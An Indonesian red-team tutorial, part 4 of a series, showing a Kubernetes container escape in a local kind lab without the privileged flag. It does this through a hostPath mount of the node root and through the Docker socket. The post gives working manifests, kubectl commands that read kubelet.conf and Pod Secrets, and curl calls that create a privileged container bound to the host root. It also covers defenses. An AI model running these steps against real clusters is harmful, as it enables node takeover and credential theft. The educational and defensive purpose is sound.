---
title: 'Kubernetes Red Teaming, Bagian 4: Escape Tanpa privileged Lewat hostPath'
date: '2026-12-14'
tags: ['kubernetes', 'security', 'containers', 'red-team']
summary: 'Tidak punya CAP_SYS_ADMIN bukan berarti aman. Satu volume hostPath atau socket runtime yang ikut ter-mount cukup untuk membaca kredensial kubelet dan menguasai node, tanpa flag privileged.'
authors: ['default']
postLayout: PostLayout
draft: false
series: 'Kubernetes Red Teaming'
seriesPart: 4
---

Bagian 2 memakai `privileged: true` dan `hostPID: true` untuk keluar ke worker
node. Bagian 3 naik ke API server lewat token ServiceAccount. Bagian ini
menutup celah yang tersisa: bagaimana kalau Pod tidak privileged, tidak punya
capability tambahan, dan token-nya biasa saja? Jawabannya ada pada keputusan
mount yang diambil sebelum container sempat berjalan.

Semua perintah di bawah memakai cluster `redteam-lab` dan context
`kind-redteam-lab` dari Bagian 0, sehingga identik di Windows, Linux, dan
macOS.

```mermaid
flowchart TB
  apply["Manifest Pod<br/>tanpa privileged"] --> psa{"PSA baseline / restricted?"}
  psa -->|"hostPath atau socket"| deny["Ditolak admission"]
  psa -->|"namespace longgar"| pod["Container start<br/>CapEff tetap kecil"]
  pod -->|"volume hostPath: / readOnly"| read["Baca kubelet.conf<br/>dan /var/lib/kubelet/pods/"]
  pod -->|"socket runtime ter-mount"| sock["docker.sock via curl<br/>container privileged + Binds /"]
  read --> node["Worker Node (T1611)"]
  sock --> node
```

## Mount diputuskan sebelum container berjalan

Escape di Bagian 2 bergantung pada `CAP_SYS_ADMIN`, baik untuk `setns()`
maupun `mount()`. Di sini capability itu tidak ada. Tetapi kubelet menyiapkan
volume Pod lebih dulu, jadi
[volume `hostPath`](https://kubernetes.io/docs/reference/storage/volume-types/)
sudah membawa filesystem node ke dalam container saat proses pertama start.
Penyerang tidak perlu syscall istimewa, cukup membaca file yang tersedia.

Dokumentasi Kubernetes menyebut dua risiko yang langsung relevan: akses ke
filesystem host bisa membuka kredensial sistem seperti kubelet, atau API
runtime, dan keduanya bisa dipakai untuk container escape atau menyerang
bagian lain cluster. Gerbang sebenarnya ada di admission:
[Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/)
level `baseline` melarang `spec.volumes[*].hostPath`. [MITRE ATT&CK
T1610](https://attack.mitre.org/techniques/T1610/) mencatat pola deploy
container untuk lalu [Escape to Host
(T1611)](https://attack.mitre.org/techniques/T1611/), termasuk lewat Docker
`create` dan `start` API.

## Vektor A: root node lewat hostPath

Siapkan Pod `sneak` di namespace `lab` dari Bagian 0. Tidak ada
`privileged`, `hostPID`, atau `capabilities` di manifest ini, dan mount-nya
sengaja `readOnly`:

```bash
kubectl apply --context kind-redteam-lab -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: sneak
  namespace: lab
spec:
  containers:
  - name: netshoot
    image: nicolaka/netshoot
    command: ["sleep", "infinity"]
    volumeMounts:
    - name: node-root
      mountPath: /host
      readOnly: true
  volumes:
  - name: node-root
    hostPath:
      path: /
      type: Directory
EOF
```

Lalu baca isinya dari dalam container:

```bash
kubectl exec -n lab sneak -- cat /host/etc/kubernetes/kubelet.conf
kubectl exec -n lab sneak -- ls /host/var/lib/kubelet/pods/
```

`kubelet.conf` adalah identitas node untuk bicara ke API server. Direktori
`/var/lib/kubelet/pods/` menyimpan Secrets dari Pod lain yang berjalan di node
yang sama. Buktikan bahwa tidak ada flag istimewa yang dipakai:

```bash
kubectl get pod sneak -n lab -o jsonpath='{.spec.containers[0].securityContext}'
kubectl exec -n lab sneak -- grep CapEff /proc/self/status
kubectl delete pod sneak -n lab
```

`CapEff` tetap kecil, tetapi file node terbaca. Itu inti perbedaannya dengan
Bagian 2: di sana penyerang menembus isolasi kernel, di sini isolasi kernel
bekerja normal dan mount-nya yang memang membawa host masuk ke container.

`readOnly` bukan perbaikan atas masalah ini. Dokumentasi Kubernetes justru
mencatat bahwa pembatasan direktori lewat validasi admission hanya efektif
kalau mount-nya diwajibkan read-only, dan read-write `hostPath` dari Pod yang
tidak dipercaya memungkinkan container mengubah file host. Read-only menahan
tulis, bukan membaca kredensial.

## Vektor B: socket runtime

Jalur kedua muncul kalau socket runtime ikut ter-mount, langsung atau lewat
direktori induknya. Dari foothold, auditnya murah:

```bash
find / -name "docker.sock" -o -name "containerd.sock" 2>/dev/null
```

Bila `/var/run/docker.sock` tersedia, API Docker bisa dipanggil lewat
[`curl --unix-socket`](https://docs.docker.com/reference/api/engine/sdk/examples/)
tanpa Docker CLI. Buat container dengan bind ke root host dan
`Privileged: true`, lalu jalankan:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/v1.57/version
curl --unix-socket /var/run/docker.sock -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["cat","/host/etc/kubernetes/kubelet.conf"],\
"HostConfig":{"Binds":["/:/host"],"Privileged":true}}' \
  -X POST http://localhost/v1.57/containers/create
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.57/containers/<ID>/start
```

Awalan `v1.57` mengikuti contoh docs Docker Engine API; sesuaikan dengan
versi API daemon.

Urutan `create` lalu `start` itu persis rantai T1610 ke T1611 yang disebut
MITRE. Di lab `redteam-lab`, jangan berharap menemukan `docker.sock`: node
kind memakai containerd, sehingga socket yang mungkin ada adalah
`/run/containerd/containerd.sock` dan berbicara gRPC, jadi eksplorasinya
butuh `ctr` atau `crictl`, bukan HTTP ala Docker Engine API.

[Panduan API server bypass
risks](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
memberi tiga kontrol untuk jalur ini: batasi akses filesystem ke socket
runtime seminimal mungkin dan sebisanya hanya untuk root, larang atau batasi
`hostPath` yang memuat socket maupun direktori induknya, serta wajibkan
mount read-only. [Protect the Docker daemon
socket](https://docs.docker.com/engine/security/protect-access/) menjelaskan
kenapa akses tulis ke socket itu setara akses root di host.

## Sisi defender

Urutannya sama seperti Bagian 2, cuma field yang diawasi berbeda. Terapkan
label PSA `enforce=baseline` atau `enforce=restricted` pada namespace workload
supaya `hostPath` ditolak sejak admission. Untuk pengecualian yang memang
perlu, wajibkan `readOnly` dan batasi path-nya, sadar bahwa read-only tidak
menyembunyikan kredensial. Audit log pembuatan Pod mencatat
`spec.volumes[*].hostPath`, sehingga alert atas field itu lebih murah daripada
mendeteksi perilaku setelahnya. Deteksi runtime Falco atau Tetragon bisa
menambah sinyal atas pembacaan `kubelet.conf` atau akses ke socket runtime.

## Uji pemahaman

<details>
<summary>Pod tanpa <code>privileged</code> membaca <code>kubelet.conf</code> node. Lewat apa: mount hostPath ke node, syscall setns ke PID 1, atau token ServiceAccount bawaan Pod?</summary>

**Jawaban: mount hostPath ke node.** Kubelet memasang volume sebelum container
berjalan, jadi filesystem node sudah ada di dalam container tanpa capability
tambahan.

</details>

<details>
<summary>Mount <code>hostPath</code> dibuat <code>readOnly</code>. Apa yang masih bisa: menulis file host baru, membaca kredensial kubelet node, atau mendapat CAP_SYS_ADMIN penuh?</summary>

**Jawaban: membaca kredensial kubelet node.** Read-only hanya menahan tulis.
`kubelet.conf` dan Secrets di `/var/lib/kubelet/pods/` tetap terbaca, itu
sebabnya dokumentasi Kubernetes menyarankan menghindari `hostPath` sama
sekali.

</details>

<details>
<summary>Socket runtime yang mungkin ada di node kind: /var/run/docker.sock, /run/crio/crio.sock, atau /run/containerd/containerd.sock?</summary>

**Jawaban: `/run/containerd/containerd.sock`.** Node kind memakai containerd.
Socket itu berbicara gRPC, jadi eksplorasinya butuh `ctr` atau `crictl`, bukan
`curl --unix-socket` ala Docker Engine API.

</details>

> [!NOTE]
> Sumber utama: dokumentasi resmi
> [Kubernetes hostPath volume types](https://kubernetes.io/docs/reference/storage/volume-types/)
> (peringatan keamanan dan contoh manifest),
> [API server bypass risks](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
> (mitigasi socket runtime), dan
> [Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/).
> Pemetaan tekniknya di
> [MITRE T1610 Deploy Container](https://attack.mitre.org/techniques/T1610/)
> dan [T1611 Escape to Host](https://attack.mitre.org/techniques/T1611/),
> dengan contoh HTTP over Unix socket dari
> [Docker Engine API](https://docs.docker.com/reference/api/engine/sdk/examples/).

Dengan `kubelet.conf` di tangan, pertanyaan berikutnya bukan lagi soal escape,
melainkan apa yang bisa dibaca lintas Pod dari identitas node itu. Jawabannya
ada di Bagian 5: token projected milik Pod lain, dibaca dari direktori kubelet.
